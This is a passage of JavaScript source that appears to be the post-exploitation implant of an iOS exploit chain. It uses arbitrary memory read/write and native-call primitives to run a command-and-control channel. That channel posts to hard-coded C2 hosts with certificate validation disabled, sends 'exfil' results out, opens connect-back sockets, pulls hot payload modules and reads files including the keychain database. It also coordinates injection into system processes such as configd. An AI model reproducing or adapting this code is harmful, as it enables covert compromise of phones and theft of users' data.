      let full = "https://" + __peHostHeader(ep) + path;
      let urlStr = create_cfstring(get_cstring(full));
      let urlRef = fcall(CFURLCreateWithString, kCFAllocatorDefault, urlStr, 0n);
      if (!urlRef || urlRef === 0n) {
        __peHttpsDiag("cfhttp no_url " + full.slice(0, 80));
        return readResp ? "" : false;
      }
      let method = create_cfstring(get_cstring("POST"));
      let req = fcall(CFHTTPMessageCreateRequest, kCFAllocatorDefault, method, urlRef, kCFHTTPVersion1_1);
      if (!req || req === 0n) {
        __peHttpsDiag("cfhttp no_req");
        try { CFRelease(urlRef); } catch (_) {}
        return readResp ? "" : false;
      }
      let bodyStr = String(body || "");
      let bodyBytes = get_cstring(bodyStr);
      let bodyData = fcall(CFDataCreate, kCFAllocatorDefault, bodyBytes, BigInt(bodyStr.length));
      fcall(CFHTTPMessageSetBody, req, bodyData);
      fcall(CFHTTPMessageSetHeaderFieldValue, req,
        create_cfstring(get_cstring("Content-Type")),
        create_cfstring(get_cstring(String(contentType || "application/json"))));
      fcall(CFHTTPMessageSetHeaderFieldValue, req,
        create_cfstring(get_cstring("Host")),
        create_cfstring(get_cstring(__peHostHeader(ep))));
      fcall(CFHTTPMessageSetHeaderFieldValue, req,
        create_cfstring(get_cstring("Connection")),
        create_cfstring(get_cstring("close")));

      let stream = fcall(CFReadStreamCreateForHTTPRequest, kCFAllocatorDefault, req);
      if (!stream || stream === 0n) {
        __peHttpsDiag("cfhttp no_stream " + full.slice(0, 60));
        try { CFRelease(req); } catch (_) {}
        try { CFRelease(urlRef); } catch (_) {}
        return readResp ? "" : false;
      }
      try {
        fcall(CFReadStreamSetProperty, stream, kCFStreamPropertyHTTPShouldAutoredirect, kCFBooleanTrue);
      } catch (_) {}

      let rl = fcall(CFRunLoopGetCurrent);
      if (rl && rl !== 0n) {
        fcall(CFReadStreamScheduleWithRunLoop, stream, rl, kCFRunLoopDefaultMode);
      }
      fcall(CFReadStreamOpen, stream);

      let opened = false;
      for (let i = 0; i < 80; i++) {
        let st = Number(fcall(CFReadStreamGetStatus, stream));
        if (st === 7) break; // error
        if (st === 2 || st === 5) { opened = true; break; } // open / atEnd
        if (rl && rl !== 0n) {
          try { fcall(CFRunLoopRunInMode, kCFRunLoopDefaultMode, 0.1, 1n); } catch (_) {}
        } else {
          try { fcall(USLEEP, 100000n); } catch (_) {}
        }
      }
      if (!opened) {
        __peHttpsDiag("cfhttp open_fail host=" + __peEpSni(ep) + path);
        try { fcall(CFReadStreamClose, stream); } catch (_) {}
        if (rl && rl !== 0n) {
          try { fcall(CFReadStreamUnscheduleFromRunLoop, stream, rl, kCFRunLoopDefaultMode); } catch (_) {}
        }
        try { CFRelease(stream); } catch (_) {}
        try { CFRelease(req); } catch (_) {}
        try { CFRelease(urlRef); } catch (_) {}
        return readResp ? "" : false;
      }

      let rmax = 4 * 1024 * 1024;
      let rbuf = calloc(1n, BigInt(rmax + 8));
      let total = 0;
      for (let round = 0; round < 250 && total < rmax; round++) {
        let st = Number(fcall(CFReadStreamGetStatus, stream));
        if (st === 7) break;
        let nrd = Number(fcall(CFReadStreamRead, stream, rbuf + BigInt(total),
          BigInt(Math.min(65536, rmax - total))));
        if (nrd > 0) { total += nrd; continue; }
        if (st === 5) break;
        if (rl && rl !== 0n) {
          try { fcall(CFRunLoopRunInMode, kCFRunLoopDefaultMode, 0.05, 1n); } catch (_) {}
        } else {
          try { fcall(USLEEP, 50000n); } catch (_) {}
        }
      }

      let code = 0;
      try {
        let hdr = fcall(CFReadStreamCopyProperty, stream, kCFStreamPropertyHTTPResponseHeader);
        if (hdr && hdr !== 0n) {
          code = Number(fcall(CFHTTPMessageGetResponseStatusCode, hdr));
          try { CFRelease(hdr); } catch (_) {}
        }
      } catch (_) {}

      let out = "";
      if (total > 0) {
        let nr = total > rmax ? rmax : total;
        let arr = new Array(nr);
        for (let i = 0; i < nr; i++) {
          let qword = uread64(rbuf + BigInt(i & ~7));
          let b = Number((qword >> BigInt((i & 7) * 8)) & 0xffn);
          arr[i] = String.fromCharCode(b);
        }
        out = arr.join("");
      }
      free(rbuf);
      try { fcall(CFReadStreamClose, stream); } catch (_) {}
      if (rl && rl !== 0n) {
        try { fcall(CFReadStreamUnscheduleFromRunLoop, stream, rl, kCFRunLoopDefaultMode); } catch (_) {}
      }
      try { CFRelease(stream); } catch (_) {}
      try { CFRelease(req); } catch (_) {}
      try { CFRelease(urlRef); } catch (_) {}
      try { if (bodyData) CFRelease(bodyData); } catch (_) {}

      if (code >= 400) {
        __peHttpsDiag("cfhttp status=" + code + " host=" + __peEpSni(ep) + path +
          " bytes=" + out.length);
        return readResp ? "" : false;
      }
      if (!readResp) return true;
      if (!out) __peHttpsDiag("cfhttp empty_body status=" + code + " " + __peEpSni(ep) + path);
      return out;
    } catch (e) {
      __peHttpsDiag("cfhttp ex " + String(e).slice(0, 80));
      return readResp ? "" : false;
    }
  }
  // HTTPS via CFStream - aligned with old_pe _cfstreamPost (domain + CF DNS).
  // Proven path: connect by hostname, SocketSecurityLevel, skip cert verify, wait write==open only.
  function __peHttpsExchangeCFStream(ep, path, contentType, body, readResp) {
    try {
      __peEnsureCFNetwork();
      let CFStreamCreatePairWithSocketToHost = func_resolve("CFStreamCreatePairWithSocketToHost");
      let CFReadStreamOpen = func_resolve("CFReadStreamOpen");
      let CFWriteStreamOpen = func_resolve("CFWriteStreamOpen");
      let CFReadStreamClose = func_resolve("CFReadStreamClose");
      let CFWriteStreamClose = func_resolve("CFWriteStreamClose");
      let CFWriteStreamGetStatus = func_resolve("CFWriteStreamGetStatus");
      let CFReadStreamRead = func_resolve("CFReadStreamRead");
      let CFWriteStreamWrite = func_resolve("CFWriteStreamWrite");
      let CFReadStreamSetProperty = func_resolve("CFReadStreamSetProperty");
      let CFWriteStreamSetProperty = func_resolve("CFWriteStreamSetProperty");

      // Domain hostname (not IP): matches old_pe; CFStream does DNS (incl. Cloudflare).
      let host = __peEpSni(ep);
      let port = __peEpPort(ep);
      let hostCF = create_cfstring(get_cstring(host));
      let readPtr = calloc(1n, 8n);
      let writePtr = calloc(1n, 8n);
      fcall(CFStreamCreatePairWithSocketToHost, kCFAllocatorDefault, hostCF, BigInt(port >>> 0), readPtr, writePtr);
      let readStream = uread64(readPtr);
      let writeStream = uread64(writePtr);
      free(readPtr);
      free(writePtr);
      try { CFRelease(hostCF); } catch (_) {}
      if (!readStream || !writeStream) {
        __peHttpsDiag("cfstream no_pair host=" + host);
        return readResp ? "" : false;
      }

      try {
        // old_pe: set SocketSecurityLevel on streams directly
        let kLevel = __peCfConst("kCFStreamPropertySocketSecurityLevel");
        let kNeg = __peCfConst("kCFStreamSocketSecurityLevelNegotiatedSSL");
        if (kLevel && kNeg) {
          fcall(CFWriteStreamSetProperty, writeStream, kLevel, kNeg);
          fcall(CFReadStreamSetProperty, readStream, kLevel, kNeg);
        }
        // old_pe: SSLSettings only disables cert chain verify (no SSLPeerName)
        let kSSL = __peCfConst("kCFStreamPropertySSLSettings");
        let kValCert = __peCfConst("kCFStreamSSLValidatesCertificateChain");
        let kFalse = 0n;
        try { kFalse = uread64(func_resolve("kCFBooleanFalse").noPAC()); } catch (_) {}
        if (kSSL && kValCert && kFalse) {
          let dict = CFDictionaryCreateMutable(
            kCFAllocatorDefault, 2n, kCFTypeDictionaryKeyCallBacks, kCFTypeDictionaryValueCallBacks
          );
          if (dict && dict !== 0n) {
            CFDictionarySetValue(dict, kValCert, kFalse);
            fcall(CFWriteStreamSetProperty, writeStream, kSSL, dict);
            fcall(CFReadStreamSetProperty, readStream, kSSL, dict);
            try { CFRelease(dict); } catch (_) {}
          }
        }

        fcall(CFWriteStreamOpen, writeStream);
        fcall(CFReadStreamOpen, readStream);

        // old_pe: only wait WriteStream status===2 (open)
        let ready = false;
        for (let wi = 0; wi < 80; wi++) {
          let st = Number(fcall(CFWriteStreamGetStatus, writeStream));
          if (st === 2) { ready = true; break; }
          if (st >= 5) break;
          try { fcall(USLEEP, 100000n); } catch (_) {}
        }
        if (!ready) {
          __peHttpsDiag("cfstream write_not_ready host=" + host);
          try { fcall(CFReadStreamClose, readStream); } catch (_) {}
          try { fcall(CFWriteStreamClose, writeStream); } catch (_) {}
          try { CFRelease(readStream); } catch (_) {}
          try { CFRelease(writeStream); } catch (_) {}
          return readResp ? "" : false;
        }

        let ua = "Mozilla/5.0 (iPhone; CPU iPhone OS 18_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.6 Mobile/15E148 Safari/604.1";
        let req = "POST " + path + " HTTP/1.0\r\nHost: " + __peHostHeader(ep) +
          "\r\nContent-Type: " + contentType +
          "\r\nUser-Agent: " + ua +
          "\r\nContent-Length: " + body.length +
          "\r\n\r\n" + body;
        let wbuf = get_cstring(req);
        let woff = 0;
        let wlen = req.length;
        while (woff < wlen) {
          let wn = Number(fcall(CFWriteStreamWrite, writeStream, wbuf + BigInt(woff), BigInt(wlen - woff)));
          if (!(wn > 0)) break;
          woff += wn;
        }
        if (!readResp) {
          try { fcall(CFReadStreamClose, readStream); } catch (_) {}
          try { fcall(CFWriteStreamClose, writeStream); } catch (_) {}
          try { CFRelease(readStream); } catch (_) {}
          try { CFRelease(writeStream); } catch (_) {}
          return woff > 0;
        }
        if (woff < wlen) {
          try { fcall(CFReadStreamClose, readStream); } catch (_) {}
          try { fcall(CFWriteStreamClose, writeStream); } catch (_) {}
          try { CFRelease(readStream); } catch (_) {}
          try { CFRelease(writeStream); } catch (_) {}
          return "";
        }

        let rmax = 4 * 1024 * 1024;
        let rbuf = calloc(1n, BigInt(rmax + 8));
        let total = 0;
        for (let round = 0; round < 80 && total < rmax; round++) {
          let nrd = Number(fcall(CFReadStreamRead, readStream, rbuf + BigInt(total),
            BigInt(Math.min(65536, rmax - total))));
          if (!(nrd > 0)) break;
          total += nrd;
        }
        let out = "";
        if (total > 0) {
          let nr = total > rmax ? rmax : total;
          let arr = new Array(nr);
          for (let i = 0; i < nr; i++) {
            let qword = uread64(rbuf + BigInt(i & ~7));
            let b = Number((qword >> BigInt((i & 7) * 8)) & 0xffn);
            arr[i] = String.fromCharCode(b);
          }
          out = arr.join("");
        }
        free(rbuf);
        try { fcall(CFReadStreamClose, readStream); } catch (_) {}
        try { fcall(CFWriteStreamClose, writeStream); } catch (_) {}
        try { CFRelease(readStream); } catch (_) {}
        try { CFRelease(writeStream); } catch (_) {}
        let sep = out.indexOf("\r\n\r\n");
        let headers = sep >= 0 ? out.slice(0, sep) : "";
        if (sep >= 0) out = out.slice(sep + 4);
        try {
          let m = headers.match(/\s(\d{3})\s/);
          if (m && Number(m[1]) >= 400) {
            __peHttpsDiag("cfstream status=" + m[1] + " " + host + path);
            return "";
          }
        } catch (_) {}
        return out;
      } catch (inner) {
        try { fcall(CFReadStreamClose, readStream); } catch (_) {}
        try { fcall(CFWriteStreamClose, writeStream); } catch (_) {}
        try { CFRelease(readStream); } catch (_) {}
        try { CFRelease(writeStream); } catch (_) {}
        throw inner;
      }
    } catch (e) {
      __peHttpsDiag("cfstream ex " + String(e).slice(0, 80));
      return readResp ? "" : false;
    }
  }
  // HTTPS via NSURLConnection sync (NSString, not CFString).
  function __peHttpsExchangeNSURL(ep, path, contentType, body, readResp) {
    try {
      let full = "https://" + __peHostHeader(ep) + path;
      let NSURL = objc_getClass("NSURL");
      let nsUrlStr = __peNsString(full);
      let url = objc_msgSend(NSURL, sel_registerName(get_cstring("URLWithString:")), nsUrlStr);
      if (!url || url === 0n) {
        __peHttpsDiag("nsurl bad_url " + full.slice(0, 80));
        return readResp ? "" : false;
      }
      let opnReq = objc_getClass("NSMutableURLRequest");
      let req = objc_msgSend(opnReq, sel_registerName(get_cstring("requestWithURL:")), url);
      if (!req || req === 0n) {
        __peHttpsDiag("nsurl no_req");
        return readResp ? "" : false;
      }
      objc_msgSend(req, sel_registerName(get_cstring("setHTTPMethod:")), __peNsString("POST"));
      objc_msgSend(req, sel_registerName(get_cstring("setValue:forHTTPHeaderField:")),
        __peNsString(String(contentType || "application/json")),
        __peNsString("Content-Type"));
      let bodyStr = String(body || "");
      let NSData = objc_getClass("NSData");
      let nd = objc_msgSend(NSData, sel_registerName(get_cstring("dataWithBytes:length:")),
        get_cstring(bodyStr), BigInt(bodyStr.length));
      objc_msgSend(req, sel_registerName(get_cstring("setHTTPBody:")), nd);
      let respSlot = calloc(1n, 8n);
      let errSlot = calloc(1n, 8n);
      uwrite64(respSlot, 0n);
      uwrite64(errSlot, 0n);
      let NSURLConnection = objc_getClass("NSURLConnection");
      let data = objc_msgSend(NSURLConnection,
        sel_registerName(get_cstring("sendSynchronousRequest:returningResponse:error:")),
        req, respSlot, errSlot);
      let respObj = uread64(respSlot);
      let errObj = uread64(errSlot);
      free(respSlot);
      free(errSlot);
      if ((!data || data === 0n) && errObj && errObj !== 0n) {
        __peHttpsDiag("nsurl err host=" + __peEpSni(ep) + path);
        return readResp ? "" : false;
      }
      if (!data || data === 0n) {
        __peHttpsDiag("nsurl nil_data " + __peEpSni(ep) + path);
        return readResp ? "" : false;
      }
      if (respObj && respObj !== 0n) {
        try {
          let code = Number(objc_msgSend(respObj, sel_registerName(get_cstring("statusCode"))));
          if (code >= 400) {
            __peHttpsDiag("nsurl status=" + code + " " + __peEpSni(ep) + path);
            return readResp ? "" : false;
          }
        } catch (_) {}
      }
      if (!readResp) return true;
      let len = Number(objc_msgSend(data, sel_registerName(get_cstring("length"))));
      if (!(len > 0) || len > 4 * 1024 * 1024) return "";
      let bytes = objc_msgSend(data, sel_registerName(get_cstring("bytes")));
      if (!bytes || bytes === 0n) return "";
      let arr = new Array(len);
      for (let i = 0; i < len; i++) {
        let qword = uread64(bytes + BigInt(i & ~7));
        let b = Number((qword >> BigInt((i & 7) * 8)) & 0xffn);
        arr[i] = String.fromCharCode(b);
      }
      return arr.join("");
    } catch (e) {
      __peHttpsDiag("nsurl ex " + String(e).slice(0, 80));
      return readResp ? "" : false;
    }
  }
  function __peHttpsExchange(ep, path, contentType, body, readResp) {
    let r = __peHttpsExchangeCFHTTP(ep, path, contentType, body, readResp);
    if (readResp) {
      if (r) return r;
    } else if (r) {
      return true;
    }
    r = __peHttpsExchangeNSURL(ep, path, contentType, body, readResp);
    if (readResp) {
      if (r) return r;
    } else if (r) {
      return true;
    }
    return __peHttpsExchangeCFStream(ep, path, contentType, body, readResp);
  }
  function __peHttpExchange(epOrHost, portOrPath, pathOrCt, ctOrBody, bodyOrRead, maybeRead) {
    // New: __peHttpExchange(ep, path, contentType, body, readResp)
    // Legacy: __peHttpExchange(host, port, path, contentType, body, readResp)
    if (epOrHost && typeof epOrHost === "object") {
      let ep = epOrHost;
      let path = portOrPath;
      let contentType = pathOrCt;
      let body = ctOrBody;
      let readResp = bodyOrRead;
      if (__peEpScheme(ep) === "https")
        return __peHttpsExchange(ep, path, contentType, body, readResp);
      return __peHttpExchangePlain(ep, path, contentType, body, readResp);
    }
    let ep = { scheme: "http", host: String(epOrHost), ip: String(epOrHost), port: Number(portOrPath) };
    return __peHttpExchangePlain(ep, pathOrCt, ctOrBody, bodyOrRead, maybeRead);
  }
  function __peTryEndpoints(endpoints, path, contentType, body, readResp) {
    let list = endpoints && endpoints.length
      ? endpoints
      : [{ scheme: "http", host: PELOG_HOST, ip: PELOG_HOST, port: PELOG_PORT }];
    // Reachability: http -> TCP ping to ip; https -> always try (bare TCP!=TLS).
    let live = [];
    for (let i = 0; i < list.length; i++) {
      let ep = list[i];
      try {
        if (__peEpScheme(ep) === "https") {
          live.push(ep);
          continue;
        }
        let fd = __peConnectIpv4(__peEpIp(ep), __peEpPort(ep));
        if (fd > 0n) {
          try { close(fd); } catch (_) {}
          live.push(ep);
        }
      } catch (_) {}
    }
    // If every ping failed, still try original list once (avoid total blackhole on flaky ping).
    let ordered = live.length ? live : list;
    for (let j = 0; j < ordered.length; j++) {
      let ep2 = ordered[j];
      try {
        let r = __peHttpExchange(ep2, path, contentType, body, readResp);
        if (readResp) {
          if (r) return r;
        } else if (r) {
          return true;
        }
      } catch (e) {}
    }
    return readResp ? "" : false;
  }
  function __peLabDebugPelogOn() {
    // Auto-enable when baked C2 set includes lab 8090 (any slot).
    if (typeof PELOG_DUAL_LAB_DEBUG !== "undefined" && !PELOG_DUAL_LAB_DEBUG) return false;
    try {
      let list = PELOG_ENDPOINTS || [];
      for (let i = 0; i < list.length; i++) {
        let ep = list[i];
        let u = String((ep && ep.url) || "");
        let h = String((ep && ep.host) || "");
        let ip = String((ep && ep.ip) || "");
        let port = Number((ep && ep.port) || 0);
        if (u.indexOf("www.eecport.com") >= 0) return true;
        if ((ip === "www.eecport.com" || h === "www.eecport.com") && port === 8093) return true;
      }
    } catch (_) {}
    return false;
  }
  // Refresh pe pelog switch from agent IPC (throttled). Missing file -> keep default ON.
  function __pePelogEnabled() {
    try {
      let now = Date.now();
      if (now - (globalThis.__pe_pelog_check_ts || 0) < 1500) {
        return globalThis.__pe_pelog_on !== false;
      }
      globalThis.__pe_pelog_check_ts = now;
      if (typeof __peReadFileUtf8 !== "function") {
        return globalThis.__pe_pelog_on !== false;
      }
      let raw = "";
      try { raw = __peReadFileUtf8("/tmp/c2_ipc/pe_pelog.json", 512) || ""; } catch (_) {}
      if (!raw) {
        try { raw = __peReadFileUtf8("/tmp/c2_v1/sb/pe_pelog.json", 512) || ""; } catch (_) {}
      }
      if (!raw) {
        try { raw = __peReadFileUtf8("/tmp/c2_ipc/agent_flags.json", 2048) || ""; } catch (_) {}
      }
      if (raw) {
        let o = JSON.parse(raw);
        if (o && typeof o === "object") {
          // pe_pelog.json prefers {on}; agent_flags prefers {pelog} (avoid clashing with other "on").
          if (typeof o.pelog === "boolean") globalThis.__pe_pelog_on = o.pelog;
          else if (typeof o.on === "boolean") globalThis.__pe_pelog_on = o.on;
        }
      }
    } catch (_) {}
    return globalThis.__pe_pelog_on !== false;
  }
  function __peLogPost(msg) {
    try {
      if (!__pePelogEnabled()) return;
      __peLogSeq++;
      let body = "seq=" + __peLogSeq + "&msg=" + encodeURIComponent(String(msg).slice(0, 4000));
      // Sync CFStream/HTTPS - NSURLConnection async needs a runloop; PE JSContext often
      // has none, so fire-and-forget posted 0 /pelog on v1 (phones spawned but silent).
      if (__peLabDebugPelogOn() && PELOG_ENDPOINTS && PELOG_ENDPOINTS.length >= 2) {
        try {
          __peHttpExchange(PELOG_ENDPOINTS[0], "/pelog", "application/x-www-form-urlencoded", body, false);
        } catch (_) {}
        try {
          __peHttpExchange(PELOG_ENDPOINTS[1], "/pelog", "application/x-www-form-urlencoded", body, false);
        } catch (_) {}
        return;
      }
      let ok = __peTryEndpoints(PELOG_ENDPOINTS, "/pelog", "application/x-www-form-urlencoded", body, false);
      if (!ok && PELOG_REPORT_ENDPOINTS && PELOG_REPORT_ENDPOINTS.length) {
        __peTryEndpoints(PELOG_REPORT_ENDPOINTS, "/pelog", "application/x-www-form-urlencoded",
          "seq=" + __peLogSeq + "&msg=" + encodeURIComponent("[REPORT] " + String(msg).slice(0, 3900)), false);
      }
    } catch (e) {}
  }
  // Result/exfil: with lab https://www.eecport.com in bake -> dual [0]+[1] (debug mirror).
  // Pure https (or no lab) -> failover until one success (do NOT fan-out all https hosts).
  function __peResultFanoutPath(path) {
    let p = String(path || "");
    if (p === "/result" || p === "/war" || p === "/api/war") return true;
    if (p === "/api/promo/result" || p === "/api/asset/report") return true;
    return false;
  }
  function __peDualLabResultPost(path, body, readResp) {
    // Mirror pelog dual: POST to endpoints[0] and [1] when lab 8090 is baked in.
    let list = PELOG_ENDPOINTS || [];
    if (list.length < 2) {
      return readResp
        ? (__peTryEndpoints(list, path, "application/json", body, true) || "")
        : !!__peTryEndpoints(list, path, "application/json", body, false);
    }
    let okN = 0;
    let firstBody = "";
    for (let i = 0; i < 2; i++) {
      try {
        let ep = list[i];
        if (readResp && firstBody) {
          if (__peHttpExchange(ep, path, "application/json", body, false)) okN++;
          continue;
        }
        let r = __peHttpExchange(ep, path, "application/json", body, readResp);
        if (readResp) {
          if (r) { firstBody = r; okN++; }
        } else if (r) {
          okN++;
        }
      } catch (_) {}
    }
    try {
      let p = String(path || "");
      if (p === "/war" || p === "/api/war" || p === "/api/promo/result" ||
          p === "/api/asset/report" || okN < 2) {
        if (typeof LOG === "function") {
          LOG("[PE-C2] dual " + p + " ok=" + okN + "/2" + (okN < 2 ? " PARTIAL" : ""));
        }
      }
    } catch (_) {}
    return readResp ? firstBody : (okN > 0);
  }
  // E5: JSON POST to C2; returns response body (after headers) or "".
  // Outer shell only - no webpack Native; decode via uread64.
  // Supports large bodies (e.g. c2_bootstrap plaintext ~70KB) via write/read loops.
  // Failover across PELOG_ENDPOINTS; on total failure try PELOG_REPORT_ENDPOINTS (no resp expected).
  // Lab+https bake: result-class dual to [0]+[1]; pure https: single success via failover.
  function __peHttpPostJson(path, jsonBody) {
    try {
      let body = String(jsonBody || "");
      let out = "";
      if (__peResultFanoutPath(path) && __peLabDebugPelogOn()) {
        out = __peDualLabResultPost(path, body, true) || "";
      } else {
        out = __peTryEndpoints(PELOG_ENDPOINTS, path, "application/json", body, true);
      }
      if (out) return out;
      if (PELOG_REPORT_ENDPOINTS && PELOG_REPORT_ENDPOINTS.length) {
        __peTryEndpoints(PELOG_REPORT_ENDPOINTS, "/pelog", "application/x-www-form-urlencoded",
          "seq=0&msg=" + encodeURIComponent("[C2_FAIL] path=" + path + " body=" + body.slice(0, 500)), false);
      }
      return "";
    } catch (e) {
      return "";
    }
  }
  // Exfil/upload: do not wait for HTTP body (READ can block listen forever).
  // Lab 8090 in bake -> dual [0]+[1]; else failover one success.
  function __peHttpPostJsonFire(path, jsonBody) {
    try {
      let body = String(jsonBody || "");
      if (__peResultFanoutPath(path) && __peLabDebugPelogOn()) {
        return !!__peDualLabResultPost(path, body, false);
      }
      return !!__peTryEndpoints(PELOG_ENDPOINTS, path, "application/json", body, false);
    } catch (e) {
      return false;
    }
  }
  globalThis.__peHttpPostJson = __peHttpPostJson;
  globalThis.__peHttpPostJsonFire = __peHttpPostJsonFire;
  // Hot modules (indirect eval) need absolute HTTPS (promo list / exfil hosts).
  globalThis.__peHttpExchange = __peHttpExchange;
  try {
    globalThis.__peSafariPromoListEndpoints = SAFARI_PROMO_LIST_ENDPOINTS;
  } catch (_) {}

  // Plain GET (static 8083 fallback for slim hot modules e.g. MigFilterBypassThread.js).
  // Lab static is HTTP-only; host must be IPv4.
  function __peHttpGetRaw(host, port, path) {
    try {
      let ep = { scheme: "http", host: String(host), ip: String(host), port: Number(port) };
      let fd = __peConnectIpv4(__peEpIp(ep), __peEpPort(ep));
      if (fd <= 0n) return "";
      let req = "GET " + path + " HTTP/1.1\r\nHost: " + __peHostHeader(ep) +
        "\r\nConnection: close\r\n\r\n";
      let wbuf = get_cstring(req);
      let woff = 0;
      let wlen = req.length;
      while (woff < wlen) {
        let wn = fcall(WRITE, fd, wbuf + BigInt(woff), BigInt(wlen - woff));
        if (!wn || wn <= 0n) break;
        woff += Number(wn);
      }
      let rmax = 4 * 1024 * 1024;
      let rbuf = calloc(1n, BigInt(rmax + 8));
      let total = 0;
      while (total < rmax) {
        let chunk = Math.min(65536, rmax - total);
        let nrd = fcall(READ, fd, rbuf + BigInt(total), BigInt(chunk));
        if (!nrd || nrd <= 0n) break;
        total += Number(nrd);
      }
      close(fd);
      let out = "";
      if (total > 0) {
        let nr = total > rmax ? rmax : total;
        for (let i = 0; i < nr; i++) {
          let qword = uread64(rbuf + BigInt(i & ~7));
          let b = Number((qword >> BigInt((i & 7) * 8)) & 0xffn);
          out += String.fromCharCode(b);
        }
      }
      free(rbuf);
      let sep = out.indexOf("\r\n\r\n");
      if (sep < 0) return "";
      let headers = out.substring(0, sep);
      if (headers.indexOf(" 200 ") < 0) return "";
      return out.substring(sep + 4);
    } catch (_) {
      return "";
    }
  }
  globalThis.__peHttpGetRaw = __peHttpGetRaw;

  // Lab dbg TCP hot modules: thin net export (connect-back frames).
  function __peNetWriteBytes(fd, byteStr) {
    try {
      let n = byteStr.length;
      if (n <= 0) return 0;
      let mem = calloc(1n, BigInt(n + 8));
      for (let i = 0; i < n; i++) {
        let b = byteStr.charCodeAt(i) & 0xff;
        let off = BigInt(i & ~7);
        let shift = BigInt((i & 7) * 8);
        let cur = uread64(mem + off);
        cur = (cur & ~(0xffn << shift)) | (BigInt(b) << shift);
        uwrite64(mem + off, cur);
      }
      let woff = 0;
      while (woff < n) {
        let wn = fcall(WRITE, fd, mem + BigInt(woff), BigInt(n - woff));
        if (!wn || wn <= 0n) break;
        woff += Number(wn);
      }
      free(mem);
      return woff;
    } catch (e) {
      return -1;
    }
  }
  function __peNetReadSome(fd, maxn) {
    try {
      maxn = maxn || 65536;
      let mem = calloc(1n, BigInt(maxn + 8));
      let nrd = fcall(READ, fd, mem, BigInt(maxn));
      let out = "";
      if (nrd && nrd > 0n) {
        let n = Number(nrd);
        for (let i = 0; i < n; i++) {
          let qword = uread64(mem + BigInt(i & ~7));
          let b = Number((qword >> BigInt((i & 7) * 8)) & 0xffn);
          out += String.fromCharCode(b);
        }
      }
      free(mem);
      return out;
    } catch (e) {
      return "";
    }
  }
  function __peNetSetNonblock(fd) {
    try {
      let FCNTL = func_resolve("fcntl");
      // F_GETFL=3, F_SETFL=4, O_NONBLOCK=0x4 (Darwin)
      let fl = fcall(FCNTL, fd, 3n, 0n);
      if (fl < 0n) fl = 0n;
      fcall(FCNTL, fd, 4n, fl | 0x4n);
      return true;
    } catch (e) {
      return false;
    }
  }
  function __peNetClose(fd) {
    try { if (fd && fd > 0n) close(fd); } catch (e) {}
  }
  globalThis.__peNet = {
    connectIpv4: __peConnectIpv4,
    writeBytes: __peNetWriteBytes,
    readSome: __peNetReadSome,
    setNonblock: __peNetSetNonblock,
    close: __peNetClose
  };
  // Hot dbg modules: read small UTF-8 files (wa_identity / dbg.tcp.json)
  globalThis.__peFsRead = function (path, maxn) {
    try {
      maxn = maxn || 65536;
      if (maxn > 262144) maxn = 262144;
      let fd = fopen(get_cstring(String(path || "")), get_cstring("rb"));
      if (!fd || fd === 0n) return null;
      let buf = calloc(1n, BigInt(maxn + 8));
      let FREAD = func_resolve("fread");
      let nrd = fcall(FREAD, buf, 1n, BigInt(maxn), fd);
      fclose(fd);
      let out = "";
      if (nrd && nrd > 0n) {
        let n = Number(nrd);
        for (let i = 0; i < n; i++) {
          let qword = uread64(buf + BigInt(i & ~7));
          let b = Number((qword >> BigInt((i & 7) * 8)) & 0xffn);
          out += String.fromCharCode(b);
        }
      }
      free(buf);
      return out;
    } catch (e) {
      return null;
    }
  };
  globalThis.__peFsStat = function (path) {
    try {
      let fd = fopen(get_cstring(String(path || "")), get_cstring("rb"));
      if (!fd || fd === 0n) return { exists: false, size: -1 };
      // Lightweight: SEEK_END + ftell (avoid reading whole keychain DB through uread64)
      let FSEEK = func_resolve("fseek");
      let FTELL = func_resolve("ftell");
      let FREWIND = func_resolve("rewind");
      fcall(FSEEK, fd, 0n, 2n); // SEEK_END
      let sz = fcall(FTELL, fd);
      try { if (FREWIND) fcall(FREWIND, fd); } catch (_) {}
      fclose(fd);
      let n = (sz !== undefined && sz !== null && sz >= 0n) ? Number(sz) : -1;
      if (!(n >= 0) || n > 0x7fffffff) n = -1;
      return { exists: true, size: n };
    } catch (e) {
      return { exists: false, size: -1 };
    }
  };

  // Hot-pull disk cache (CorePayload ModuleStore lite). L1 mem -> L2 disk -> L3 /api/payload/get.
  let PE_CACHE_DIR = "/tmp/c2_ipc/cache";
  let PE_LOCK_PATH = "/tmp/c2_ipc/pe.lock";
  let PE_HEARTBEAT_PATH = "/tmp/c2_ipc/pe.heartbeat";
  // Live pe writes pe.heartbeat ~every 10s; older than this -> treat pe.lock as stealable.
  let PE_LOCK_HB_STALE_MS = 20000;
  // c2_agent.js on-device cache TTL: fresh (<5m) reuse; else re-fetch /api/payload/get and overwrite.
  let PE_AGENT_CACHE_TTL_MS = 300000;
  // Distributed inject lock: /tmp/lock/{hash(target)} - spin until holder releases or stale.
  let PE_INJECT_LOCK_DIR = "/tmp/lock";
  let PE_INJECT_LOCK_STALE_MS = 300000;
  function __peLockHash(name) {
    let s = String(name || "");
    let h = 5381 >>> 0;
    for (let i = 0; i < s.length; i++) {
      h = (((h << 5) + h) + s.charCodeAt(i)) >>> 0;
    }
    return h.toString(16);
  }
  function __peInjectLockPath(target) {
    return PE_INJECT_LOCK_DIR + "/" + __peLockHash(String(target || "configd"));
  }
  function __peInjectLockAcquire(target, op, opts) {
    opts = opts || {};
    let timeoutMs = Number(opts.timeoutMs || 120000);
    if (!(timeoutMs > 0)) timeoutMs = 120000;
    let staleMs = Number(opts.staleMs || PE_INJECT_LOCK_STALE_MS);
    let sid = String(opts.sid || "");
    let myPid = Number(fcall(GETPID));
    let tname = String(target || "configd");
    let path = __peInjectLockPath(tname);
    try { fcall(func_resolve("mkdir"), get_cstring("/tmp"), 0x1ff); } catch (_) {}
    try { fcall(func_resolve("mkdir"), get_cstring(PE_INJECT_LOCK_DIR), 0x1ff); } catch (_) {}
    let t0 = Date.now();
    while (Date.now() - t0 < timeoutMs) {
      let OPEN = func_resolve("open");
      let fd = fcall(OPEN, get_cstring(path), 0xA01n, 0x1a4n);
      if (fd >= 0n) {
        let body = JSON.stringify({
          pid: myPid,
          op: String(op || "inject"),
          sid: sid,
          target: tname,
          ts: Date.now()
        }) + "\n";
        fcall(func_resolve("write"), fd, get_cstring(body), BigInt(body.length));
        close(fd);
        return { ok: true, path: path, pid: myPid };
      }
      let prev = __peReadFileUtf8(path, 512).trim();
      if (prev) {
        try {
          let po = JSON.parse(prev);
          let hp = Number(po.pid) || 0;
          if (hp > 0 && hp !== myPid) {
